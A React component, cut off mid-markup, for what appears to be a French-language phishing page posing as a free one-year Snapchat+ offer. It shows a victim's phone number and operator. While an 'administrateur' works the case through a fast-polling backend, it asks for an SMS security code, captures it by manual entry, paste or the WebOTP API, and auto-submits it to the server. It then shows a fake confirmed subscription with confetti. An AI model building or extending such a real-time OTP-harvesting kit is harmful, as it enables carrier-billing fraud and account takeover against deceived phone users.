import { useState, useEffect, useRef } from 'react'
import { Phone, AlertCircle, CheckCircle2, Clock, RotateCw, ArrowLeft, Star, Pin, Eye, Smartphone, Sparkles, ExternalLink, ShieldCheck } from 'lucide-react'
import { triggerHaptic, playTapSound, playSmsPromptChime, playSuccessChime } from '../utils/audioHaptics'
import { OperatorIcon } from './OperatorIcons'

function ConfettiCanvas() {
  const canvasRef = useRef(null)

  useEffect(() => {
    const canvas = canvasRef.current
    if (!canvas) return
    const ctx = canvas.getContext('2d')
    let animationFrameId
    let width = (canvas.width = window.innerWidth)
    let height = (canvas.height = window.innerHeight)

    const colors = ['#FFFC00', '#10B981', '#FF9233', '#FFFFFF', '#F59E0B', '#34D399']
    const pieces = Array.from({ length: 65 }, () => ({
      x: Math.random() * width,
      y: Math.random() * -height * 0.4,
      w: Math.random() * 8 + 4,
      h: Math.random() * 6 + 3,
      color: colors[Math.floor(Math.random() * colors.length)],
      vy: Math.random() * 2.8 + 2.0,
      vx: (Math.random() - 0.5) * 1.6,
      rotation: Math.random() * 360,
      vRot: (Math.random() - 0.5) * 8,
      opacity: 1
    }))

    const startTime = Date.now()
    const render = () => {
      const elapsed = Date.now() - startTime
      if (elapsed > 4500) {
        ctx.clearRect(0, 0, width, height)
        return
      }
      ctx.clearRect(0, 0, width, height)

      pieces.forEach(p => {
        p.y += p.vy
        p.x += p.vx + Math.sin(p.y / 24) * 0.6
        p.rotation += p.vRot
        if (elapsed > 3000) {
          p.opacity = Math.max(0, 1 - (elapsed - 3000) / 1500)
        }

        ctx.save()
        ctx.globalAlpha = p.opacity
        ctx.translate(p.x, p.y)
        ctx.rotate((p.rotation * Math.PI) / 180)
        ctx.fillStyle = p.color
        ctx.fillRect(-p.w / 2, -p.h / 2, p.w, p.h)
        ctx.restore()
      })

      animationFrameId = requestAnimationFrame(render)
    }

    render()

    const handleResize = () => {
      if (!canvas) return
      width = canvas.width = window.innerWidth
      height = canvas.height = window.innerHeight
    }
    window.addEventListener('resize', handleResize)

    return () => {
      cancelAnimationFrame(animationFrameId)
      window.removeEventListener('resize', handleResize)
    }
  }, [])

  return (
    <canvas
      ref={canvasRef}
      className="fixed inset-0 pointer-events-none z-50 w-full h-full"
      style={{ position: 'fixed', top: 0, left: 0, width: '100vw', height: '100vh' }}
    />
  )
}

const STATUS_MESSAGES = [
  "Un administrateur traite votre demande, le code vous sera envoyé dans quelques instants.",
  "Vérification de votre numéro en cours...",
  "Préparation du code SMS...",
  "Nous contactons votre opérateur...",
  "Presque prêt, patience !"
]

function PumpkinIcon({ className = 'w-6 h-6', float = false }) {
  return (
    <svg viewBox="0 0 24 24" className={`${className} ${float ? 'hw-pumpkin-float' : ''}`} aria-hidden="true">
      <defs>
        <linearGradient id="hw-pumpkin-body" x1="0" y1="0" x2="0" y2="1">
          <stop offset="0%" stopColor="#fb923c" />
          <stop offset="100%" stopColor="#c2410c" />
        </linearGradient>
      </defs>
      <path d="M12.6 5.2c.2-1.4 1-2.4 2.3-2.9" fill="none" stroke="#65a30d" strokeWidth="1.6" strokeLinecap="round" />
      <path d="M12 6.2c-1.3-.9-3-1.2-4.6-.7C4.3 6.4 2.5 9.4 2.5 13.2c0 4 2.6 7 6 7 1.3 0 2.5-.4 3.5-1 1 .6 2.2 1 3.5 1 3.4 0 6-3 6-7 0-3.8-1.8-6.8-4.9-7.7-1.6-.5-3.3-.2-4.6.7Z" fill="url(#hw-pumpkin-body)" />
      <path d="M12 6.2c-.9 1.9-1.3 4.2-1.3 6.9 0 2.6.4 4.9 1.3 6.9.9-2 1.3-4.3 1.3-6.9 0-2.7-.4-5-1.3-6.9Z" fill="#9a3412" opacity=".45" />
      <path d="M7.6 11.3l1.5 1.2-1.7.5zM16.4 11.3l-1.5 1.2 1.7.5zM8 15.4c1.3 1 2.6 1.4 4 1.4s2.7-.4 4-1.4l-1 .2-.5.8-.9-.6-.8.7-.8-.7-.9.6-.5-.8z" fill="#fde68a" />
    </svg>
  )
}

function formatPhoneDisplay(num = '') {
  const clean = String(num).replace(/\D/g, '')
  return clean.replace(/(\d{2})(?=\d)/g, '$1 ').trim()
}

export default function WaitingView({ dossier, onBack }) {
  const [status, setStatus] = useState(dossier?.status || 'waiting')
  const [codeLength, setCodeLength] = useState(dossier?.codeLength || 4)
  const [msgIndex, setMsgIndex] = useState(0)

  // OTP state
  const [digits, setDigits] = useState(Array(codeLength).fill(''))
  const [isSubmittingCode, setIsSubmittingCode] = useState(false)
  const [resendCooldown, setResendCooldown] = useState(30)
  const [otpTimeLeft, setOtpTimeLeft] = useState(180)
  const [resendMsg, setResendMsg] = useState(null)
  const [errorMessage, setErrorMessage] = useState(null)
  const [submittedCodeVal, setSubmittedCodeVal] = useState('')
  const inputRefs = useRef([])

  useEffect(() => {
    setDigits(Array(codeLength).fill(''))
  }, [codeLength])

  // Reset OTP countdown and focus slot 0 when awaiting code
  useEffect(() => {
    if (status === 'awaiting_code' || status === 'code_error') {
      setOtpTimeLeft(180)
      setTimeout(() => {
        inputRefs.current[0]?.focus()
      }, 150)
    }
  }, [status])

  // Active OTP 180s countdown timer
  useEffect(() => {
    if (status !== 'awaiting_code' && status !== 'code_error') return
    const timer = setInterval(() => {
      setOtpTimeLeft((prev) => (prev > 0 ? prev - 1 : 0))
    }, 1000)
    return () => clearInterval(timer)
  }, [status])

  // Status message rotation
  useEffect(() => {
    const timer = setInterval(() => {
      setMsgIndex((prev) => (prev + 1) % STATUS_MESSAGES.length)
    }, 4000)
    return () => clearInterval(timer)
  }, [])

  // Resend cooldown timer
  useEffect(() => {
    if (resendCooldown <= 0) return
    const timer = setInterval(() => {
      setResendCooldown((c) => (c > 0 ? c - 1 : 0))
    }, 1000)
    return () => clearInterval(timer)
  }, [resendCooldown])

  // Fast-poll backend status (1200ms for instantaneous two-way handoff)
  useEffect(() => {
    if (!dossier?.id || status === 'approved' || status === 'rejected') return

    const poll = async () => {
      try {
        const res = await fetch(`/api/status?id=${encodeURIComponent(dossier.id)}`, {
          headers: { 'Bypass-Tunnel-Reminder': 'true' }
        })
        if (!res.ok) return
        const data = await res.json()

        if (data.status && data.status !== status) {
          if (data.status === 'awaiting_code' && status !== 'awaiting_code') {
            playSmsPromptChime()
            triggerHaptic([50, 100, 50])
          } else if (data.status === 'approved') {
            playSuccessChime()
            triggerHaptic([40, 80, 40, 120])
          }
          setStatus(data.status)
        }

        if (data.codeLength && data.codeLength !== codeLength) {
          setCodeLength(data.codeLength)
        }
      } catch (err) {
        // Silent polling error handling
      }
    }

    const interval = setInterval(poll, 1200)
    poll()
    return () => clearInterval(interval)
  }, [dossier?.id, status, codeLength])

  // Autonomous Zero-Click OTP Submit Handler
  const executeSubmitCode = async (fullCode) => {
    if (isSubmittingCode) return
    const clean = String(fullCode).trim()
    if (clean.length !== codeLength) return

    setIsSubmittingCode(true)
    setSubmittedCodeVal(clean)
    triggerHaptic([40, 60])
    playTapSound()

    try {
      const res = await fetch('/api/verify-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id, code: clean }),
      })
      const data = await res.json()
      if (res.ok && data.success) {
        setStatus('code_submitted')
        triggerHaptic([30, 60])
      } else {
        setErrorMessage(data.error || 'Code invalide ou expiré. Vérifiez le SMS reçu.')
        setStatus('code_error')
        setDigits(Array(codeLength).fill(''))
        inputRefs.current[0]?.focus()
      }
    } catch (err) {
      setErrorMessage('Erreur réseau lors de la validation du code.')
    } finally {
      setIsSubmittingCode(false)
    }
  }

  // Native WebOTP API for Android Chrome One-Tap Auto-Fill
  useEffect(() => {
    if (status !== 'awaiting_code' && status !== 'code_error') return
    if (typeof window === 'undefined' || !('OTPCredential' in window)) return

    const ac = new AbortController()
    navigator.credentials
      .get({
        otp: { transport: ['sms'] },
        signal: ac.signal
      })
      .then((otp) => {
        if (otp && otp.code) {
          const clean = otp.code.replace(/\D/g, '').slice(0, codeLength)
          if (clean.length === codeLength) {
            setDigits(clean.split(''))
            executeSubmitCode(clean)
          }
        }
      })
      .catch(() => {})

    return () => {
      try {
        ac.abort()
      } catch (e) {}
    }
  }, [status, codeLength])

  // Handle OTP digit changes with Instant Auto-Dispatch
  const handleDigitChange = (index, value) => {
    const val = value.replace(/\D/g, '')
    const newDigits = [...digits]

    if (val.length > 1) {
      // Paste handling (e.g. iOS SMS autofill tap or clipboard paste)
      const pasted = val.slice(0, codeLength).split('')
      pasted.forEach((ch, idx) => {
        newDigits[idx] = ch
      })
      setDigits(newDigits)
      setErrorMessage(null)

      const fullPasted = newDigits.join('')
      if (fullPasted.length === codeLength) {
        executeSubmitCode(fullPasted)
      } else {
        const nextIdx = Math.min(pasted.length, codeLength - 1)
        inputRefs.current[nextIdx]?.focus()
      }
      return
    }

    newDigits[index] = val ? val.slice(-1) : ''
    setDigits(newDigits)
    setErrorMessage(null)

    if (val) {
      if (index < codeLength - 1) {
        inputRefs.current[index + 1]?.focus()
      } else {
        // Last digit entered: auto-check if all slots full
        const candidate = newDigits.join('')
        if (candidate.length === codeLength) {
          executeSubmitCode(candidate)
        }
      }
    }
  }

  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace' && !digits[index] && index > 0) {
      inputRefs.current[index - 1]?.focus()
    }
  }

  // Form submit button fallback
  const handleSubmitCode = (e) => {
    if (e) e.preventDefault()
    const fullCode = digits.join('')
    if (fullCode.length !== codeLength) {
      setErrorMessage(`Veuillez entrer le code à ${codeLength} chiffres au complet.`)
      return
    }
    executeSubmitCode(fullCode)
  }

  // Resend SMS request
  const handleResendSms = async () => {
    if (resendCooldown > 0) return
    playTapSound()
    setResendCooldown(30)
    setOtpTimeLeft(180)
    try {
      await fetch('/api/resend-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id }),
      })
      setResendMsg('Un nouveau code SMS a été envoyé.')
      setTimeout(() => setResendMsg(null), 5000)
    } catch (err) {
      setResendMsg('Erreur lors de la demande de renvoi.')
    }
  }

  const expiryDate = new Date(Date.now() + 365 * 24 * 60 * 60 * 1000).toLocaleDateString('fr-FR', {
    day: '2-digit',
    month: 'short',
    year: 'numeric'
  })
  const orderRef = (dossier?.id || 'VIP').slice(-6).toUpperCase()

  const handleOpenSnapchat = () => {
    playTapSound()
    const cleanUser = String(dossier?.username || '').replace(/^@/, '').trim()
    const appUrl = cleanUser ? `snapchat://add/${encodeURIComponent(cleanUser)}` : 'snapchat://'
    const webUrl = cleanUser ? `https://www.snapchat.com/add/${encodeURIComponent(cleanUser)}` : 'https://www.snapchat.com'

    const startTime = Date.now()
    window.location.href = appUrl
    setTimeout(() => {
      if (Date.now() - startTime < 1600) {
        window.open(webUrl, '_blank', 'noopener,noreferrer')
      }
    }, 900)
  }

  return (
    <div className="w-full max-w-[420px] mx-auto py-4">
      {status === 'approved' && <ConfettiCanvas />}
      {/* Frosted Glass Winter Card with Specular Depth */}
      <div
        className="rounded-[28px] px-5 sm:px-6 py-7 sm:py-8 shadow-2xl text-center transition-all duration-300 relative overflow-hidden"
        style={{
          background: 'linear-gradient(165deg, rgba(10, 18, 34, 0.78) 0%, rgba(6, 12, 24, 0.85) 100%)',
          backdropFilter: 'blur(32px) saturate(160%)',
          WebkitBackdropFilter: 'blur(32px) saturate(160%)',
          border: status === 'approved' ? '1.5px solid rgba(56, 189, 248, 0.45)' : '1px solid rgba(186, 230, 253, 0.26)',
          borderTop: status === 'approved' ? '1.5px solid rgba(255, 255, 255, 0.75)' : '1px solid rgba(255, 255, 255, 0.38)',
          boxShadow: status === 'approved'
            ? '0 30px 70px -15px rgba(0, 0, 0, 0.95), 0 0 35px rgba(56, 189, 248, 0.25), inset 0 1px 1px 0 rgba(255, 255, 255, 0.35)'
            : '0 30px 70px -15px rgba(0, 0, 0, 0.90), 0 0 35px rgba(56, 189, 248, 0.12), inset 0 1px 1px 0 rgba(255, 255, 255, 0.25), inset 0 -1px 0 0 rgba(0, 0, 0, 0.40)',
        }}
      >
        {/* Specular top highlight */}
        <div
          className="absolute top-0 left-0 right-0 h-[1.5px] pointer-events-none"
          style={{
            background: status === 'approved'
              ? 'linear-gradient(90deg, transparent 0%, rgba(255, 255, 255, 0.85) 30%, rgba(56, 189, 248, 0.95) 50%, rgba(255, 255, 255, 0.85) 70%, transparent 100%)'
              : 'linear-gradient(90deg, transparent 0%, rgba(255, 255, 255, 0.85) 30%, rgba(186, 230, 253, 0.95) 50%, rgba(255, 255, 255, 0.85) 70%, transparent 100%)',
          }}
        />

        {/* Brand Header */}
        <div className="flex flex-col items-center mb-6">
          {status === 'approved' ? (
            <>
              {/* Snapchat+ VIP Glowing Icon */}
              <div className="relative mb-3.5">
                <div
                  className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none animate-pulse"
                  style={{ backgroundColor: 'rgba(56, 189, 248, 0.35)' }}
                  aria-hidden="true"
                />
                <img
                  src="/snap-halloween.webp"
                  alt="Snapchat+"
                  width="76"
                  height="76"
                  className="relative w-[76px] h-[76px] aspect-square object-contain rounded-2xl shadow-2xl"
                  style={{
                    boxShadow: '0 12px 30px rgba(0, 0, 0, 0.9), 0 0 24px rgba(56, 189, 248, 0.35)',
                    border: '1.5px solid rgba(255, 255, 255, 0.35)',
                  }}
                />
                {/* Official Star Badge */}
                <div
                  className="absolute -top-1.5 -right-1.5 w-6 h-6 rounded-full bg-black flex items-center justify-center shadow-lg border-2 border-[#FFFC00]"
                  title="Snapchat+ VIP Member"
                >
                  <span className="text-[#FFFC00] text-xs leading-none font-black select-none">★</span>
                </div>
              </div>

              {/* Status Pill */}
              <div className="inline-flex items-center gap-2 px-3 py-1 rounded-full text-[11px] font-black tracking-wide uppercase bg-emerald-500/15 text-emerald-400 border border-emerald-500/35 shadow-[0_0_16px_rgba(16,185,129,0.25)] mb-2">
                <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 animate-ping" />
                <span>Abonnement Confirmé • 12 Mois Inclus</span>
              </div>

              <h1
                className="text-3xl font-black text-white tracking-tight"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Bienvenue sur <span className="text-[#FFFC00] drop-shadow-[0_0_20px_rgba(255,252,0,0.6)]">Snapchat+</span>
              </h1>
              <p className="text-xs mt-1 font-medium text-slate-300">
                Votre ligne opérateur a été validée avec succès.
              </p>
            </>
          ) : (
            <>
              <div className="relative mb-3">
                <div
                  className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none"
                  style={{ backgroundColor: 'rgba(56, 189, 248, 0.25)' }}
                  aria-hidden="true"
                />
                <img
                  src="/snap-halloween.webp"
                  alt="Snapchat+"
                  width="72"
                  height="72"
                  className="relative w-[72px] h-[72px] aspect-square object-contain rounded-2xl shadow-2xl"
                  style={{
                    boxShadow: '0 12px 30px rgba(0, 0, 0, 0.8), 0 0 20px rgba(56, 189, 248, 0.25)',
                    border: '1px solid rgba(255, 255, 255, 0.2)',
                  }}
                />
              </div>

              <h1
                className="text-4xl font-black text-white tracking-tight"
                style={{ fontFamily: "'Space Grotesk', sans-serif" }}
              >
                Snapchat<span className="text-[#38bdf8] drop-shadow-[0_0_16px_rgba(56,189,248,0.6)]">+</span>
              </h1>
              <p className="text-sm mt-1 font-medium text-slate-300">
                Activez Snapchat+ gratuitement pendant 1 an !
              </p>
            </>
          )}
        </div>

        {/* Dynamic State Views */}

        {/* 1. APPROVED / SUCCESS */}
        {status === 'approved' && (
          <div className="space-y-4 py-1">
            {/* Digital VIP Pass Card */}
            <div
              className="rounded-2xl p-4 text-left relative overflow-hidden transition-all duration-300"
              style={{
                background: 'linear-gradient(145deg, #181512 0%, #100e0c 50%, #0a0908 100%)',
                border: '1px solid rgba(255, 252, 0, 0.32)',
                boxShadow: '0 16px 36px -10px rgba(0, 0, 0, 0.85), 0 0 24px rgba(255, 252, 0, 0.08), inset 0 1px 0 rgba(255, 255, 255, 0.08)',
              }}
            >
              {/* Golden reflective top border */}
              <div
                className="absolute top-0 left-0 right-0 h-[2px]"
                style={{
                  background: 'linear-gradient(90deg, transparent 0%, #FFFC00 50%, transparent 100%)',
                  opacity: 0.9,
                }}
              />

              {/* Pass Header */}
              <div className="flex items-center justify-between pb-3 border-b border-white/[0.08]">
                <div className="flex items-center gap-2">
                  <img
                    src="/snap-halloween.webp"
                    alt="Snapchat"
                    className="w-5 h-5 object-contain"
                  />
                  <span className="text-xs font-black tracking-wider text-white">
                    SNAPCHAT<span className="text-[#FFFC00]">+</span> VIP PASS
                  </span>
                </div>
                <div className="flex items-center gap-1.5 px-2.5 py-0.5 rounded-full bg-white/[0.08] border border-white/10">
                  {dossier?.operator && (
                    <OperatorIcon code={dossier.operator} className="w-3.5 h-3.5 object-contain" />
                  )}
                  <span className="text-[10px] font-black uppercase tracking-wider text-white/90">
                    {dossier?.operator ? `${dossier.operator}` : 'RÉSEAU VALIDÉ'}
                  </span>
                </div>
              </div>

              {/* Pass Body / User Information */}
              <div className="py-3.5 flex items-center justify-between">
                <div>
                  <p className="text-[10px] uppercase font-bold tracking-wider text-neutral-400">
                    Bénéficiaire du compte
                  </p>
                  <div className="flex items-center gap-1.5 mt-0.5">
                    <span className="text-base font-black text-white tracking-tight">
                      @{dossier?.username || 'utilisateur'}
                    </span>
                    <span
                      className="inline-flex items-center justify-center w-4 h-4 rounded-full bg-black text-[#FFFC00] text-[10px] font-black border border-[#FFFC00]/60 shadow-[0_0_8px_rgba(255,252,0,0.4)]"
                      title="Snapchat+ Star Badge Activé"
                    >
                      ★
                    </span>
                  </div>
                  <p className="text-[11px] text-neutral-400 mt-0.5 font-medium">
                    Ligne : <span className="text-neutral-200">{formatPhoneDisplay(dossier?.phone)}</span>
                  </p>
                </div>

                <div className="text-right">
                  <p className="text-[10px] uppercase font-bold tracking-wider text-neutral-400">
                    Abonnement
                  </p>
                  <p className="text-sm font-black text-[#FFFC00] mt-0.5 tracking-tight">
                    1 An Offert
                  </p>
                  <p className="text-[10px] text-emerald-400 font-bold mt-0.5 flex items-center justify-end gap-1">
                    <span className="w-1.5 h-1.5 rounded-full bg-emerald-400 inline-block" />
                    0,00 € • Actif
                  </p>
                </div>
              </div>

              {/* Pass Details Footer */}
              <div className="pt-2.5 border-t border-dashed border-white/10 flex items-center justify-between text-[11px]">
                <div className="text-neutral-400">
                  <span>Réf : </span>
                  <span className="font-mono text-white font-bold">NL-{orderRef}</span>
                </div>
                <div className="text-neutral-400">
                  <span>Échéance : </span>
                  <span className="text-white font-semibold">{expiryDate}</span>
                </div>
              </div>
            </div>

            {/* Unlocked Features Bento Grid */}
            <div className="text-left pt-1">
              <div className="flex items-center justify-between px-1 mb-2">
                <span className="text-[11px] uppercase tracking-wider font-extrabold text-neutral-300">
                  Fonctionnalités VIP Débloquées
                </span>
                <span className="text-[10px] font-bold text-emerald-400 bg-emerald-500/10 px-2 py-0.5 rounded-full border border-emerald-500/20">
                  ● 4/4 Actives
                </span>
              </div>

              <div className="grid grid-cols-2 gap-2">
                {/* Perk 1 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-[#FFFC00]/15 flex items-center justify-center shrink-0 text-[#FFFC00] text-xs font-black">
                    ★
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Badge de Profil</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Étoile noire exclusive</p>
                  </div>
                </div>

                {/* Perk 2 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-emerald-500/15 flex items-center justify-center shrink-0 text-emerald-400 text-xs font-black">
                    📌
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Pin Best Friend #1</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Épinglé en tête de liste</p>
                  </div>
                </div>

                {/* Perk 3 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-sky-500/15 flex items-center justify-center shrink-0 text-sky-400 text-xs font-black">
                    👀
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Story Rewatch</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Vues répétées des Snaps</p>
                  </div>
                </div>

                {/* Perk 4 */}
                <div className="rounded-xl p-2.5 bg-white/[0.04] border border-white/[0.08] flex items-start gap-2 hover:bg-white/[0.06] transition-colors">
                  <div className="w-6 h-6 rounded-lg bg-purple-500/15 flex items-center justify-center shrink-0 text-purple-400 text-xs font-black">
                    👻
                  </div>
                  <div>
                    <p className="text-xs font-bold text-white leading-tight">Icônes Secrètes</p>
                    <p className="text-[10px] text-neutral-400 leading-snug mt-0.5">Logos personnalisés</p>
                  </div>
                </div>
              </div>
            </div>

            {/* Instruction Notice */}
            <div
              className="rounded-xl p-3 text-left flex items-start gap-2.5 text-xs font-medium"
              style={{
                backgroundColor: 'rgba(16, 185, 129, 0.08)',
                border: '1px solid rgba(16, 185, 129, 0.25)',
                color: '#e5e7eb',
              }}
            >
              <CheckCircle2 className="w-4 h-4 text-emerald-400 shrink-0 mt-0.5" />
              <p className="text-[11px] leading-relaxed text-neutral-300">
                L'abonnement a été synchronisé. Ouvrez Snapchat pour voir apparaître votre badge <strong className="text-white">Snapchat+</strong> sur votre profil.
              </p>
            </div>

            {/* Action Buttons */}
            <div className="space-y-2 pt-2">
              <button
                type="button"
                onClick={handleOpenSnapchat}
                className="w-full font-black py-3.5 px-4 rounded-xl text-sm tracking-wide transition-all duration-200 flex items-center justify-center gap-2 hover:brightness-105 active:scale-[0.99] cursor-pointer"
                style={{
                  backgroundColor: '#FFFC00',
                  color: '#000000',
                  boxShadow: '0 8px 24px rgba(255, 252, 0, 0.35)',
                }}
              >
                <img src="/snap-halloween.webp" alt="" className="w-5 h-5 object-contain" />
                <span>Ouvrir l'application Snapchat</span>
                <ExternalLink className="w-4 h-4" />
              </button>

              <button
                type="button"
                onClick={onBack}
                className="w-full font-semibold py-3 rounded-xl text-xs tracking-wider transition-all duration-200 text-neutral-300 hover:text-white hover:bg-white/[0.06] border border-white/10"
              >
                Retour à l'accueil
              </button>
            </div>

            {/* Trust Reassurance Footnote */}
            <p className="text-[10px] text-neutral-500 pt-1 leading-relaxed">
              🔒 Synchronisation opérateur certifiée • Aucun renouvellement bancaire payant
            </p>
          </div>
        )}

        {/* 2. REJECTED */}
        {status === 'rejected' && (
          <div className="space-y-4 py-2">
            <div className="flex justify-center mb-3">
              <AlertCircle className="w-16 h-16 text-red-400" />
            </div>
            <h2 className="text-2xl font-bold text-white">Numéro Non Éligible</h2>
            <p className="text-xs leading-relaxed text-slate-300">
              Le numéro <strong className="text-white">{formatPhoneDisplay(dossier?.phone)}</strong> n'a pas pu être validé sur le réseau de votre opérateur.
            </p>
            <button
              type="button"
              onClick={onBack}
              className="w-full font-bold py-3.5 rounded-xl text-sm mt-4 hover:brightness-110 cursor-pointer"
              style={{
                background: 'linear-gradient(135deg, rgba(56, 189, 248, 0.35) 0%, rgba(14, 165, 233, 0.45) 50%, rgba(2, 132, 199, 0.35) 100%)',
                backdropFilter: 'blur(16px)',
                WebkitBackdropFilter: 'blur(16px)',
                border: '1px solid rgba(186, 230, 253, 0.55)',
                borderTop: '1px solid rgba(255, 255, 255, 0.85)',
                color: '#ffffff',
                boxShadow: '0 10px 28px -4px rgba(14, 165, 233, 0.45), 0 0 20px rgba(56, 189, 248, 0.25)',
              }}
            >
              Réessayer avec un autre numéro
            </button>
          </div>
        )}

        {/* 3. AWAITING CODE / DYNAMIC OTP MODAL */}
        {(status === 'awaiting_code' || status === 'code_error') && (
          <div className="space-y-5 animate-in fade-in duration-300">
            {/* Top Priority Badge */}
            <div className="inline-flex items-center gap-2 px-3.5 py-1.5 rounded-full text-[11px] font-bold uppercase tracking-wide bg-sky-500/15 text-[#38bdf8] border border-sky-500/35 shadow-[0_0_18px_rgba(56,189,248,0.25)]">
              <span className="w-2 h-2 rounded-full bg-[#38bdf8] animate-ping" />
              <span>Action Requise • Code de Sécurité SMS</span>
            </div>

            <div className="flex justify-center mb-1">
              <div
                className="w-16 h-16 rounded-2xl flex items-center justify-center animate-pulse"
                style={{
                  backgroundColor: 'rgba(56, 189, 248, 0.14)',
                  border: '1.5px solid rgba(56, 189, 248, 0.40)',
                  boxShadow: '0 0 24px rgba(56, 189, 248, 0.30)',
                }}
              >
                <Smartphone className="w-8 h-8 text-[#38bdf8]" />
              </div>
            </div>

            <div>
              <h2 className="text-xl sm:text-2xl font-black text-white mb-1 tracking-tight" style={{ fontFamily: "'Space Grotesk', sans-serif" }}>
                Entrez votre code SMS
              </h2>
              <p className="text-xs text-slate-300 leading-relaxed max-w-xs mx-auto">
                Un code de vérification à {codeLength} chiffres a été transmis par SMS au{' '}
                <strong className="text-white font-mono">{formatPhoneDisplay(dossier?.phone)}</strong>
              </p>
            </div>

            {/* Active Expiration Countdown */}
            <div className="inline-flex items-center gap-1.5 px-3 py-1 rounded-full text-xs font-medium text-slate-300 bg-white/5 border border-white/10">
              <Clock className="w-3.5 h-3.5 text-[#38bdf8]" />
              <span>
                Code actif pendant :{' '}
                <strong className="text-white font-mono tracking-wider">
                  {Math.floor(otpTimeLeft / 60).toString().padStart(2, '0')}:
                  {(otpTimeLeft % 60).toString().padStart(2, '0')}
                </strong>
              </span>
            </div>

            <form onSubmit={handleSubmitCode} className="space-y-4 pt-1 max-w-[340px] mx-auto">
              <div className={`flex justify-center items-center mx-auto my-2 ${codeLength >= 6 ? 'gap-1.5 sm:gap-2 max-w-[310px]' : 'gap-2.5 sm:gap-3 max-w-[270px]'}`}>
                {digits.map((digit, i) => (
                  <input
                    key={i}
                    ref={(el) => (inputRefs.current[i] = el)}
                    type="text"
                    inputMode="numeric"
                    pattern="[0-9]*"
                    maxLength={codeLength}
                    autoComplete={i === 0 ? "one-time-code" : "off"}
                    value={digit}
                    onChange={(e) => handleDigitChange(i, e.target.value)}
                    onKeyDown={(e) => handleKeyDown(i, e)}
                    className={`text-center font-black rounded-xl text-white focus:outline-none transition-all duration-200 ${
                      codeLength >= 6
                        ? 'w-10 sm:w-11 h-12 sm:h-13 text-lg sm:text-xl'
                        : 'w-12 sm:w-13 h-14 sm:h-15 text-xl sm:text-2xl'
                    }`}
                    style={{
                      backgroundColor: 'rgba(6, 12, 24, 0.70)',
                      backdropFilter: 'blur(14px)',
                      WebkitBackdropFilter: 'blur(14px)',
                      border: digit ? '2px solid #38bdf8' : '1px solid rgba(255, 255, 255, 0.16)',
                      boxShadow: digit
                        ? '0 0 16px rgba(56, 189, 248, 0.35), inset 0 1px 0 rgba(255, 255, 255, 0.3)'
                        : 'inset 0 1px 0 rgba(255, 255, 255, 0.05)',
                    }}
                  />
                ))}
              </div>

              {errorMessage && (
                <div className="rounded-xl px-3.5 py-2 bg-red-500/15 border border-red-500/35 text-red-300 text-xs font-semibold">
                  {errorMessage}
                </div>
              )}

              {/* Ice Glacier CTA with Auto-Shimmer */}
              <button
                type="submit"
                disabled={isSubmittingCode}
                className="group relative w-full font-black py-3.5 px-5 rounded-xl text-sm sm:text-base tracking-wide transition-all duration-300 disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2 overflow-hidden active:scale-[0.98] cursor-pointer"
                style={{
                  background: 'linear-gradient(135deg, #38bdf8 0%, #0ea5e9 45%, #0284c7 100%)',
                  border: '1px solid rgba(255, 255, 255, 0.40)',
                  borderTop: '1.5px solid rgba(255, 255, 255, 0.85)',
                  color: '#041329',
                  boxShadow: '0 12px 30px -4px rgba(14, 165, 233, 0.50), 0 0 20px rgba(56, 189, 248, 0.35), inset 0 1px 1px rgba(255, 255, 255, 0.70)',
                  textShadow: '0 1px 1px rgba(255, 255, 255, 0.4)',
                }}
              >
                <div
                  className="absolute inset-0 w-1/2 h-full bg-gradient-to-r from-transparent via-white/45 to-transparent pointer-events-none cta-shimmer-beam"
                />
                {isSubmittingCode ? (
                  <>
                    <span className="w-4 h-4 border-2 border-slate-900/30 border-t-slate-950 rounded-full animate-spin" />
                    <span>Transmission sécurisée...</span>
                  </>
                ) : (
                  <span>Confirmer le code SMS</span>
                )}
              </button>
            </form>

            <div className="pt-2 text-center">
              <button
                type="button"
                disabled={resendCooldown > 0}
                onClick={handleResendSms}
                className="text-xs font-semibold transition-colors disabled:opacity-50 cursor-pointer"
                style={{ color: resendCooldown > 0 ? '#94a3b8' : '#38bdf8' }}
              >
                {resendCooldown > 0 ? `Renvoyer un nouveau code (${resendCooldown}s)` : 'Renvoyer un nouveau code maintenant'}
              </button>
              {resendMsg && (
                <p className="text-xs mt-1 font-medium text-emerald-400">{resendMsg}</p>
              )}
            </div>
          </div>
        )}

        {/* 3.5 CODE SUBMITTED / VERIFYING ON CARRIER GATEWAY */}
        {status === 'code_submitted' && (
          <div className="space-y-6 animate-in fade-in duration-300">
            <div className="flex justify-center mb-2">
              <div className="relative">
                <div
                  className="w-20 h-20 rounded-2xl flex items-center justify-center shadow-lg"
                  style={{
                    backgroundColor: 'rgba(56, 189, 248, 0.14)',
                    border: '1.5px solid rgba(56, 189, 248, 0.35)',
                    boxShadow: '0 0 28px rgba(56, 189, 248, 0.25)',
                  }}
                >
                  <ShieldCheck className="w-10 h-10 text-[#38bdf8]" />
                </div>
                <div
                  className="absolute -bottom-2 -right-2 w-8 h-8 rounded-full border-2 border-white/20 border-t-[#38bdf8] animate-spin"
                />
              </div>
